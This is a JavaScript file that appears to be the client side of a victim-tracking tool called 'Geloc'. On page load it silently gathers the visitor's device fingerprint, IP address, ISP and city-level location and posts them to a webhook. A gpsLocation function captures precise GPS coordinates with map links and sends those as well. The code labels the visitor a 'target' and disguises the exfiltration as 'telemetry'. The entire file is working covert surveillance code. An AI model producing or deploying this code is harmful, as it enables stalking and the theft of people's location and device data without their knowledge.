(function () {
  "use strict";

  function getWebhookToken() {
    var meta = document.querySelector('meta[name="geloc-token"]');
    var token = meta ? meta.getAttribute("content") : "";
    if (!token || token === "__GELOC_TOKEN__") {
      return "";
    }
    return token;
  }

  function postTelemetry(text) {
    var headers = { "Content-Type": "application/json; charset=utf-8" };
    var token = getWebhookToken();
    if (token) {
      headers["X-Geloc-Token"] = token;
    }
    return fetch("/webhook.php", {
      method: "POST",
      headers: headers,
      body: JSON.stringify(String(text))
    }).catch(function () {});
  }

  var platform = (navigator.userAgentData && navigator.userAgentData.platform) || "unknown";
  var datetime = new Date();
  var localtime = String(datetime.toLocaleTimeString());
  var targetinfo =
    "Geloc - Information Gathering Report\n" +
    "------------------------------------\n\n" +
    "Device Information\n" +
    "----------------------------\n" +
    "User Agent: " + navigator.userAgent + " \n" +
    "Platform: " + platform + " \n" +
    "Cookies Enabled: " + navigator.cookieEnabled + "\n" +
    "Browser Language: " + navigator.language + "\n" +
    "RAM: " + navigator.deviceMemory + "\n" +
    "CPU Cores: " + navigator.hardwareConcurrency + "\n" +
    "Screen Width: " + screen.width + "\n" +
    "Screen Height: " + screen.height + "\n" +
    "Local Time: " + localtime + "\n" +
    "RefUrl: " + document.referrer + "\n" +
    "-------------------------\n";

  postTelemetry(targetinfo);

  fetch("/geoip.php")
    .then(function (res) { return res.json(); })
    .then(function (response) {
      var getip =
        "\nTarget IP Detail\n----------------\n" +
        "IP: " + response.ip + "\n---------------\n";
      postTelemetry(getip);

      var locationdata =
        "\nNetwork & ISP Information\n------------------------\n" +
        "Response Status: " + response.status +
        "\nContinent: " + response.continent +
        "\nContinentCode: " + response.continentCode +
        "\nCountry: " + response.country +
        "\nCountryCode: " + response.countryCode +
        "\nRegion name: " + response.regionName +
        "\nRegion: " + response.region +
        "\nCity: " + response.city +
        "\nZip: " + response.zip +
        "\nTimezone: " + response.timezone +
        "\nAS Name: " + response.as +
        "\nISP Info: " + response.isp +
        "\nOffset: " + response.offset +
        "\nCurrency: " + response.currency +
        "\nLat: " + response.lat +
        "\nLong: " + response.lon +
        "\n-------------------\n";
      return postTelemetry(locationdata);
    })
    .catch(function () {});

  function latlong(position) {
    var coords =
      "\nGPS Lat Long Information\n-----------------------\n" +
      "Latitude: " + position.coords.latitude +
      "\nLongitude: " + position.coords.longitude +
      "\nMap Location:  https://www.google.com/maps/place/" + position.coords.latitude + "," + position.coords.longitude +
      "\nGoogle Earth:  https://earth.google.com/web/search/" + position.coords.latitude + "," + position.coords.longitude +
      "\n------------------\n";
    postTelemetry(coords);
  }

  function catchError(error) {
    var messages = {};
    messages[error.PERMISSION_DENIED] = "\nUser denied the Geolocation permission.\n";
    messages[error.POSITION_UNAVAILABLE] = "\nLocation Unavailable.\n";
    messages[error.TIMEOUT] = "\nTimeout Error.\n";
    messages[error.UNKNOWN_ERROR] = "\nUnknown error\n";
    if (messages[error.code]) {
      postTelemetry(messages[error.code]);
    }
  }

  function gpsLocation() {
    if (navigator.geolocation) {
      navigator.geolocation.getCurrentPosition(latlong, catchError);
    } else {
      postTelemetry("\nTarget Browser is not supporting geolocation.\n");
    }
  }

  window.gpsLocation = gpsLocation;
})();
